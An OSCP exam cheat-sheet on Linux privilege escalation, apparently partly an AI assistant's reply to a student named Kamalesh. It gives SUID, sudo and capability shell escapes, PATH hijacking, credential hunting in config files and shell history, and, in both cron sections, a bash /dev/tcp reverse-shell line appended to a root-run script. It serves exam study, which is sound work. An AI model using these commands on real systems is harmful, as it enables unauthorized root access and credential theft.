
---

## 🔹 LEVEL 1 – “Free Points” Linux Paths (Very Common, Easy–Medium)

These appear in **almost every OSCP set**.

---

### 1. **SUID Binary Abuse**

**Difficulty:** ⭐⭐ (easy once you spot it)  
**Frequency:** 🔥🔥🔥🔥🔥 (extremely common)

**How it appears**

- You get low shell
    
- Run:
    

```bash
find / -perm -4000 -type f 2>/dev/null

find / -perm -4000 -exec ls -l {} \; 2>/dev/null
```

**Typical wins**

- `/usr/bin/find`
    
- `/usr/bin/vim`
    
- `/usr/bin/nmap`
    
- `/usr/bin/python`
    
- `/usr/bin/bash`
    

**Exploit pattern**

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
bash -p
vim -> :!/bin/sh
```

**Root path:** Instant.

---

### 2. **Sudo Misconfiguration**

**Difficulty:** ⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```bash
sudo -l
```

**Common patterns**

- `(ALL) NOPASSWD: /usr/bin/vim`
    
- `(root) /usr/bin/python /opt/script.py`
    

**Exploit**

- If editable script → modify to spawn shell
    
- If binary allowed → GTFOBins
    

**This wins exams constantly.**

---

### 3. **Writable Cron Job**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥

**Check**

```bash
crontab -l
ls -la /etc/cron*
```

**Pattern**

- Root runs script every minute
    
- Script is writable by you
    

**Exploit**

```bash
echo "bash -i >& /dev/tcp/10.10.14.X/4444 0>&1" >> script.sh
```

Wait → root shell.

---

### 4. **Kernel Exploit (DirtyCow, OverlayFS, etc.)**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥

**When**

- Old kernel (3.x, 4.x)
    
- No easy sudo / SUID
    

**Workflow**

```bash
uname -a
searchsploit linux kernel <version>
```

**Typical**

- DirtyCow
    
- OverlayFS
    
- Baron Samedit (sudo 1.8.x)
    

---

## 🔹 LEVEL 2 – “Classic OSCP” Paths (Medium, Very Likely)

---

### 5. **Credential Reuse from Config Files**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

This is HUGE in OSCP.

**Check**

```bash
grep -R "password" /var/www /etc /opt 2>/dev/null
cat config.php
cat .env
```

**Patterns**

- DB creds reused for:
    
    - SSH
        
    - `su`
        
    - sudo
        

**This wins many machines.**

---

### 6. **Writable Service Binary / Systemd Service**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥

**Check**

```bash
ps aux | grep root
systemctl list-units --type=service
```

If:

- Service runs as root
    
- Binary or script writable
    

→ Modify → restart → root shell.

---

### 7. **PATH Hijacking**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥

**Pattern**

- Root runs script calling `ls`, `tar`, `cp` without full path
    
- PATH includes writable dir
    

**Exploit**

```bash
echo "/bin/bash" > ls
chmod +x ls
export PATH=.:$PATH
```

Wait for cron / service.

---

## 🔹 LEVEL 3 – “Trickier but Exam-Realistic” (Medium–Hard)

These appear 1–2 times per exam set.

---

### 8. **Capabilities Abuse**

**Difficulty:** ⭐⭐⭐⭐  
**Frequency:** 🔥🔥

**Check**

```bash
getcap -r / 2>/dev/null
```

If you see:

- `cap_setuid+ep`
    
- `python`, `perl`, `vim`
    

**Exploit**

```bash
python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

### 9. **NFS no_root_squash**

**Difficulty:** ⭐⭐⭐⭐  
**Frequency:** 🔥🔥

**Check**

```bash
showmount -e <ip>
```

If mounted with `no_root_squash` → mount → write SUID root bash.

---

### 10. **Docker Group / LXD Group**

**Difficulty:** ⭐⭐⭐⭐  
**Frequency:** 🔥🔥🔥

**Check**

```bash
id
groups
```

If in:

- `docker`
    
- `lxd`
    

→ Full root via container escape.

---

## 🔹 LEVEL 4 – “Rare / Hard / Usually Last Resort”

---

### 11. **Library Hijacking (LD_PRELOAD, .so injection)**

**Difficulty:** ⭐⭐⭐⭐⭐  
**Frequency:** 🔥

Only when binary runs as root and loads libs dynamically.

---

### 12. **Logrotate / Log Poisoning / Exotic Cron Bugs**

**Difficulty:** ⭐⭐⭐⭐⭐  
**Frequency:** 🔥

Low probability in exam.

---

## 🔥 OSCP LINUX QUICK PRIORITY FLOW (EXAM MODE)

This is your **real exam mental checklist**:

---

### Step 1 – Immediate Enumeration (2 minutes)

```bash
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

---

### Step 2 – Config & Cred Hunting

```bash
grep -R "pass" /var/www /opt /etc 2>/dev/null
cat ~/.bash_history
ls -la /home/*
```

Try:

- `su root`
    
- `ssh root@localhost`
    

---

### Step 3 – Scheduled Tasks / Services

```bash
crontab -l
ls -la /etc/cron*
ps aux | grep root
```

---

### Step 4 – Kernel Check

```bash
uname -a
searchsploit kernel <ver>
```

---
Perfect — this is exactly what you need right now.  
Here is a **true one-page OSCP Linux PrivEsc Cheat-Sheet** distilled from **real exam patterns**.

Save this. Memorize this. This alone can win you multiple machines.

---

# 🔐 OSCP LINUX PRIVESC – ONE PAGE CHEAT-SHEET

## 🔹 0. BASIC CONTEXT

```bash
id
whoami
hostname
uname -a
```

---

## 🔹 1. SUDO (HIGHEST PRIORITY)

```bash
sudo -l
```

### If you see:

- `NOPASSWD`
    
- Any binary you can control
    

👉 Check GTFOBins immediately.

**Common instant roots**

```bash
sudo vim -c ':!/bin/sh'
sudo python -c 'import os; os.system("/bin/sh")'
sudo bash
sudo nmap --interactive
```

---

## 🔹 2. SUID BINARIES (VERY HIGH PAYOFF)

```bash
find / -perm -4000 -type f 2>/dev/null
```

### High-value binaries

- bash
    
- find
    
- vim
    
- nmap
    
- python
    
- perl
    

**Exploit**

```bash
bash -p
find . -exec /bin/sh -p \; -quit
vim -> :!/bin/sh
```

---

## 🔹 3. CREDENTIAL HUNTING (CONFIG REUSE = EXAM GOLD)

```bash
grep -R "pass" /var/www /opt /etc 2>/dev/null
cat ~/.bash_history
cat /var/www/html/config.php
cat /var/www/.env
```

Try:

```bash
su root
ssh root@localhost
```

---

## 🔹 4. CRON JOBS (ROOT SCHEDULED TASKS)

```bash
crontab -l
ls -la /etc/cron*
```

If root runs writable script:

```bash
echo "bash -i >& /dev/tcp/10.10.14.X/4444 0>&1" >> script.sh
```

Wait → root shell.

---

## 🔹 5. SYSTEMD / SERVICES

```bash
ps aux | grep root
systemctl list-units --type=service
```

If:

- Service runs as root
    
- Binary/script writable
    

👉 Modify + restart → root

---

## 🔹 6. PATH HIJACKING

Check scripts:

```bash
cat /opt/*.sh
```

If command without full path + PATH writable:

```bash
echo "/bin/bash" > ls
chmod +x ls
export PATH=.:$PATH
```

Wait for cron/service.

---

## 🔹 7. CAPABILITIES

```bash
getcap -r / 2>/dev/null
```

If python/perl/vim has `cap_setuid`:

```bash
python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

## 🔹 8. KERNEL EXPLOITS

```bash
uname -a
searchsploit linux kernel <version>
```

High probability:

- DirtyCow
    
- OverlayFS
    
- Baron Samedit
    

Compile & run → root.

---

## 🔹 9. NFS

```bash
showmount -e <ip>
```

If `no_root_squash`:

- Mount
    
- Drop SUID bash
    
- Root
    

---

## 🔹 10. DOCKER / LXD

```bash
groups
```

If in:

- docker
    
- lxd
    

👉 Container escape = root.

---

# ⚡ EXAM MODE – 10 COMMAND ROUTINE (RUN THIS EVERY TIME)

Memorize this flow:

```bash
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
grep -R "pass" /var/www /opt /etc 2>/dev/null
crontab -l
ls -la /etc/cron*
ps aux | grep root
groups
```

---

# 🥇 REAL OSCP ROOT PATH PROBABILITY

|Technique|Chance|
|---|---|
|SUID abuse|🔥🔥🔥🔥🔥|
|sudo -l|🔥🔥🔥🔥🔥|
|Cred reuse|🔥🔥🔥🔥🔥|
|Cron|🔥🔥🔥🔥|
|Kernel|🔥🔥🔥🔥|
|PATH|🔥🔥🔥|
|Capabilities|🔥🔥|
|Docker/LXD|🔥🔥|

---

# 🎯 FINAL STRATEGY (IMPORTANT FOR YOU)

Kamalesh — with your background:

- You **do NOT need fancy tricks**
    
- OSCP Linux = **pattern recognition**
    

Your 90% wins will come from:

1. `sudo -l`
    
2. SUID
    
3. Config creds
    
4. Cron
    
5. Kernel
    

If those fail → THEN go deeper.

---

If you want, next I can give you:

- 🔹 **Windows PrivEsc one-page OSCP sheet** (even more important)
    
- 🔹 **AD pivot cheat-sheet**
    
- 🔹 **Exam time management strategy (machine order, flags, breaks)**